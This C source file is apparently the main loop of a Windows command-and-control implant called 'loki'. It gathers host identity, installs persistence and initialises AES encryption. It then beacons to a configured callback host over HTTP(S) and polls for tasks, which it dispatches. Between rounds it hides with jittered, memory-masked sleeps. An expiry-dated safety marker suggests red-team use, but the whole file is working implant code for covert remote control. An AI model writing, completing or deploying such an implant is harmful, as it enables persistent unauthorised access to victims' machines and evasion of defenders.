#include "loki/command.h"
#include "loki/crypto.h"
#include "loki/identity.h"
#include "loki/persist.h"
#include "loki/protocol.h"
#include "loki/safety.h"
#include "loki/session.h"
#include "loki/sleep_mask.h"
#include "loki/transport.h"
#include "loki_config.h"

#include <windows.h>
#include <bcrypt.h>

#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>

#ifndef LOKI_SLEEP_SECONDS
#define LOKI_SLEEP_SECONDS 15U
#endif
#ifndef LOKI_JITTER_PERCENT
#define LOKI_JITTER_PERCENT 20U
#endif
#ifndef LOKI_DORMANT_SLEEP_MS
#define LOKI_DORMANT_SLEEP_MS 300000U
#endif

static bool marker_valid(void)
{
    return loki_safety_validate(LOKI_MARKER_PATH, LOKI_MARKER_TOKEN,
                                 LOKI_BUILT_UNIX, LOKI_EXPIRES_UNIX);
}

static void dormant(loki_sleep_mask *mask)
{
    for (;;) {
        loki_sleep_masked(mask, (DWORD)LOKI_DORMANT_SLEEP_MS);
        if (marker_valid()) {
            return;
        }
    }
}

static uint32_t random_u32(void)
{
    uint32_t value = 0U;
    if (BCryptGenRandom(NULL, (PUCHAR)&value, sizeof(value),
                        BCRYPT_USE_SYSTEM_PREFERRED_RNG) < 0) {
        return 0U;
    }
    return value;
}

static DWORD jittered_sleep_ms(void)
{
    uint64_t base = (uint64_t)LOKI_SLEEP_SECONDS * 1000ULL;
    uint64_t jitter = LOKI_JITTER_PERCENT > 90U ? 90U : LOKI_JITTER_PERCENT;
    uint64_t span;
    uint64_t value;
    uint64_t result;

    if (base == 0U) {
        base = 1000U;
    }
    span = (base * jitter) / 100ULL;
    value = (uint64_t)random_u32();
    result = base - span;
    if (span > 0U) {
        result += value % (span * 2ULL + 1ULL);
    }
    if (result < 250U) {
        result = 250U;
    }
    if (result > MAXDWORD) {
        result = MAXDWORD;
    }
    return (DWORD)result;
}

static bool agent_checkin(loki_transport *transport,
                          const loki_identity *identity,
                          uint8_t callback_uuid[LOKI_UUID_SIZE],
                          uint8_t *frame,
                          size_t frame_capacity,
                          uint8_t *response,
                          size_t response_capacity)
{
    size_t frame_length = 0U;
    size_t response_length = 0U;
    return loki_session_build_checkin(identity, frame, frame_capacity,
                                       &frame_length) &&
           loki_transport_exchange(transport, LOKI_PAYLOAD_UUID,
                                    frame, frame_length, response,
                                    response_capacity, &response_length) &&
           loki_session_parse_checkin(response, response_length, callback_uuid);
}

static bool agent_poll(loki_transport *transport,
                       const uint8_t callback_uuid[LOKI_UUID_SIZE],
                       loki_task tasks[LOKI_MAX_TASKS],
                       size_t *task_count,
                       uint8_t *frame,
                       size_t frame_capacity,
                       uint8_t *response,
                       size_t response_capacity)
{
    size_t frame_length = 0U;
    size_t response_length = 0U;
    return loki_session_build_task_request(frame, frame_capacity,
                                            &frame_length) &&
           loki_transport_exchange(transport, callback_uuid,
                                    frame, frame_length, response,
                                    response_capacity, &response_length) &&
           loki_session_parse_task_response(response, response_length,
                                             tasks, LOKI_MAX_TASKS,
                                             task_count);
}

int WINAPI WinMain(HINSTANCE instance, HINSTANCE previous,
                   LPSTR command_line, int show_command)
{
    loki_identity identity;
    loki_crypto crypto;
    loki_transport transport;
    loki_sleep_mask sleep_mask;
    loki_task tasks[LOKI_MAX_TASKS];
    uint8_t callback_uuid[LOKI_UUID_SIZE];
    uint8_t *frame = NULL;
    uint8_t *response = NULL;
    size_t task_count = 0U;
    size_t index;
    bool crypto_ready = false;
    bool transport_ready = false;
    bool connected = false;

    (void)instance;
    (void)previous;
    (void)command_line;
    (void)show_command;
    ZeroMemory(&identity, sizeof(identity));
    ZeroMemory(&crypto, sizeof(crypto));
    ZeroMemory(&transport, sizeof(transport));
    ZeroMemory(&sleep_mask, sizeof(sleep_mask));
    ZeroMemory(tasks, sizeof(tasks));
    ZeroMemory(callback_uuid, sizeof(callback_uuid));

    if (!loki_sleep_mask_init(&sleep_mask)) {
        sleep_mask.ready = false;
    }
    while (!loki_identity_collect(&identity)) {
        loki_sleep_masked(&sleep_mask, (DWORD)LOKI_DORMANT_SLEEP_MS);
    }
    if (!marker_valid()) {
        dormant(&sleep_mask);
    }
    (void)loki_persist_ensure();
    while (!loki_crypto_init(&crypto, LOKI_AES_KEY)) {
        loki_sleep_masked(&sleep_mask, (DWORD)LOKI_DORMANT_SLEEP_MS);
    }
    crypto_ready = true;
    frame = (uint8_t *)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY,
                                 LOKI_FRAME_CAPACITY);
    response = (uint8_t *)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY,
                                    LOKI_FRAME_CAPACITY);
    if (frame == NULL || response == NULL) {
        goto cleanup;
    }

    for (;;) {
        if (!marker_valid()) {
            if (transport_ready) {
                loki_transport_destroy(&transport);
                transport_ready = false;
                connected = false;
            }
            dormant(&sleep_mask);
            (void)loki_persist_ensure();
        }
        if (!transport_ready) {
            if (!loki_transport_init(&transport, &crypto, LOKI_CALLBACK_HOST,
                                      (INTERNET_PORT)LOKI_CALLBACK_PORT,
                                      LOKI_CALLBACK_PATH, LOKI_USER_AGENT,
                                      LOKI_CALLBACK_TLS != 0)) {
                loki_sleep_masked(&sleep_mask, jittered_sleep_ms());
                continue;
            }
            transport_ready = true;
        }
        if (!connected) {
            if (!agent_checkin(&transport, &identity, callback_uuid,
                               frame, LOKI_FRAME_CAPACITY,
                               response, LOKI_FRAME_CAPACITY)) {
                loki_transport_destroy(&transport);
                transport_ready = false;
                loki_sleep_masked(&sleep_mask, jittered_sleep_ms());
                continue;
            }
            connected = true;
        }
        if (!agent_poll(&transport, callback_uuid, tasks, &task_count,
                        frame, LOKI_FRAME_CAPACITY, response,
                        LOKI_FRAME_CAPACITY)) {
            loki_transport_destroy(&transport);
            transport_ready = false;
            connected = false;
            loki_sleep_masked(&sleep_mask, jittered_sleep_ms());
            continue;
        }
        for (index = 0U; index < task_count; ++index) {
            if (!loki_command_dispatch(&transport, callback_uuid, &tasks[index],
                                        frame, LOKI_FRAME_CAPACITY, response,
                                        LOKI_FRAME_CAPACITY)) {
                loki_transport_destroy(&transport);
                transport_ready = false;
                connected = false;
                break;
            }
        }
        loki_sleep_masked(&sleep_mask, jittered_sleep_ms());
    }

cleanup:
    if (transport_ready) {
        loki_transport_destroy(&transport);
    }
    if (crypto_ready) {
        loki_crypto_destroy(&crypto);
    }
    if (frame != NULL) {
        SecureZeroMemory(frame, LOKI_FRAME_CAPACITY);
        HeapFree(GetProcessHeap(), 0U, frame);
    }
    if (response != NULL) {
        SecureZeroMemory(response, LOKI_FRAME_CAPACITY);
        HeapFree(GetProcessHeap(), 0U, response);
    }
    loki_sleep_mask_destroy(&sleep_mask);
    SecureZeroMemory(&identity, sizeof(identity));
    SecureZeroMemory(&crypto, sizeof(crypto));
    SecureZeroMemory(&transport, sizeof(transport));
    SecureZeroMemory(tasks, sizeof(tasks));
    SecureZeroMemory(callback_uuid, sizeof(callback_uuid));
    return 0;
}